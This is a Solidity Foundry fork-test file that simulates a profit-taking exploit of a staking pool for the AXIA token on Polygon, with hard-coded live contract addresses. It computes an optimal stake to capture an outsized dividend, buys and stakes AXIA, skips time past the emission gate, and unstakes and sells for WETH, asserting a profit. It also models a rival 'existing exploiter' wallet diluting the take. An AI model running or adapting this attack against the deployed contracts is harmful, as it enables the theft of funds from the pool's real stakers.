// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IAxia is IERC20 { function nextDayTime() external view returns (uint256); function currentDay() external view returns (uint256); }
interface ILonePool {
    function totalFrozen() external view returns (uint256);
    function frozenOf(address) external view returns (uint256);
    function dividendsOf(address) external view returns (uint256);
    function MIN_DIVIDENDS_DUR() external view returns (uint256);
    function StakeTokens(uint256) external;
    function UnstakeTokens(uint256) external;
}
interface IUniV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

/// @notice Fork simulation of EX-274 at a fresh pin. Uses no external libs.
contract PackageSim {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IAxia constant AXIA = IAxia(0x49690541E3f6E933A9aa3cFFEe6010a7BB5B72d7);
    IERC20 constant WETH = IERC20(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
    ILonePool constant LONE = ILonePool(0x6c43CD84F2199eeF1e7FcF169357b6c7948EfE03);
    IUniV2Pair constant PAIR = IUniV2Pair(0xFa447eeC17206c4948cba28a229346AF925C2B07);
    IUniV2Pair constant QPAIR = IUniV2Pair(0xadbF1854e5883eB8aa7BAf50705338739e558E5b);
    uint256 constant S = 188984342752180664062500;
    address constant ATTACKER = address(0xA11CE);
    address constant COMPETITOR = 0xA954A54c7920fE9Bf8a66E67fbA5a24518257453;

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function setUp() public {
        string memory rpc = vm.envOr("POLYGON_FORK_RPC", string("https://polygon.drpc.org"));
        uint256 pin = vm.envOr("FORK_BLOCK", uint256(99926000));
        vm.createSelectFork(rpc, pin);
        vm.deal(ATTACKER, 10 ether);
        vm.prank(address(QPAIR));
        require(WETH.transfer(ATTACKER, 0.02 ether), "dry WETH funding");
    }

    function optimalX() internal view returns (uint256 x, uint256 poolBal, uint256 frozen) {
        poolBal = AXIA.balanceOf(address(LONE));
        frozen = LONE.totalFrozen();
        uint256 raw = (poolBal * frozen) / (S - poolBal);
        x = (raw * 999) / 1000;
    }
    function getAmountIn(uint256 amountOut, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        return reserveIn * amountOut * 1000 / ((reserveOut - amountOut) * 997) + 1;
    }
    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 a = amountIn * 997;
        return a * reserveOut / (reserveIn * 1000 + a);
    }
    function buyAndStake(address who, uint256 x) internal {
        vm.startPrank(who);
        (uint112 rA, uint112 rW,) = PAIR.getReserves();
        uint256 wethIn = getAmountIn(x, uint256(rW), uint256(rA));
        require(WETH.transfer(address(PAIR), wethIn), "WETH xfer");
        PAIR.swap(x, 0, who, "");
        require(AXIA.approve(address(LONE), type(uint256).max), "approve");
        LONE.StakeTokens(x);
        vm.stopPrank();
    }
    function claimAndSell(address who) internal returns (uint256 divs, uint256 trig) {
        vm.startPrank(who);
        uint256 b0 = AXIA.balanceOf(who);
        AXIA.transfer(who, 0);
        trig = AXIA.balanceOf(who) - b0;
        uint256 x = LONE.frozenOf(who);
        uint256 before = AXIA.balanceOf(who);
        LONE.UnstakeTokens(x);
        divs = AXIA.balanceOf(who) - before - x;
        uint256 all = AXIA.balanceOf(who);
        (uint112 rA, uint112 rW,) = PAIR.getReserves();
        uint256 out = getAmountOut(all, uint256(rA), uint256(rW));
        require(AXIA.transfer(address(PAIR), all), "AXIA xfer");
        PAIR.swap(0, out, who, "");
        vm.stopPrank();
    }

    function test_PackageSim_NoCompetition() public {
        uint256 pinTs = block.timestamp;
        uint256 nd = AXIA.nextDayTime();
        (uint256 x, uint256 poolBal, uint256 frozen) = optimalX();
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("pin_timestamp", pinTs);
        emit log_named_uint("nextDayTime", nd);
        emit log_named_uint("seconds_to_gate", nd - pinTs);
        emit log_named_uint("pool_balance_before", poolBal);
        emit log_named_uint("total_frozen_before", frozen);
        emit log_named_uint("optimal_X", x);
        uint256 weth0 = WETH.balanceOf(ATTACKER);
        buyAndStake(ATTACKER, x);
        emit log_named_uint("axia_bought_and_staked", x);
        vm.warp(nd + 1);
        (uint256 divs, uint256 trig) = claimAndSell(ATTACKER);
        uint256 weth1 = WETH.balanceOf(ATTACKER);
        emit log_named_uint("dividend_axia", divs);
        emit log_named_uint("trigger_reward_axia", trig);
        emit log_named_uint("pool_balance_after", AXIA.balanceOf(address(LONE)));
        emit log_named_uint("weth_before", weth0);
        emit log_named_uint("weth_after", weth1);
        emit log_named_uint("profit_weth", weth1 - weth0);
        require(divs > 46000 ether, "dividend below expected");
        require(weth1 > weth0, "no profit");
    }

    function test_PackageSim_OversizeReverts() public {
        uint256 poolBal = AXIA.balanceOf(address(LONE));
        uint256 frozen = LONE.totalFrozen();
        uint256 raw = (poolBal * frozen) / (S - poolBal);
        uint256 x = raw * 105 / 100; // 5% over cap
        buyAndStake(ATTACKER, x);
        vm.warp(AXIA.nextDayTime() + 1);
        vm.startPrank(ATTACKER);
        AXIA.transfer(ATTACKER, 0);
        bool reverted;
        try LONE.UnstakeTokens(x) { reverted = false; } catch { reverted = true; }
        vm.stopPrank();
        emit log_named_uint("oversize_reverted", reverted ? 1 : 0);
        require(reverted, "oversize should revert");
    }

    function test_PackageSim_CompetitorRestake() public {
        // Base-case stake first (we execute now at pin), then existing exploiter a954
        // (holds 667,193.366527 AXIA at pin) restakes after observing our stake before emission.
        (uint256 x,,) = optimalX();
        uint256 weth0 = WETH.balanceOf(ATTACKER);
        buyAndStake(ATTACKER, x);
        uint256 compBal = AXIA.balanceOf(COMPETITOR);
        emit log_named_uint("competitor_axia_balance", compBal);
        uint256 compStake = compBal;
        require(compStake > 0, "competitor empty");
        vm.startPrank(COMPETITOR);
        require(AXIA.approve(address(LONE), type(uint256).max), "comp approve");
        LONE.StakeTokens(compStake);
        vm.stopPrank();
        vm.warp(AXIA.nextDayTime() + 1);
        (uint256 divs, uint256 trig) = claimAndSell(ATTACKER);
        uint256 weth1 = WETH.balanceOf(ATTACKER);
        emit log_named_uint("our_stake_X", x);
        emit log_named_uint("dividend_axia_diluted", divs);
        emit log_named_uint("trigger_reward_axia", trig);
        emit log_named_uint("profit_weth_diluted", weth1 - weth0);
        require(weth1 > weth0, "diluted case still positive");
    }
}
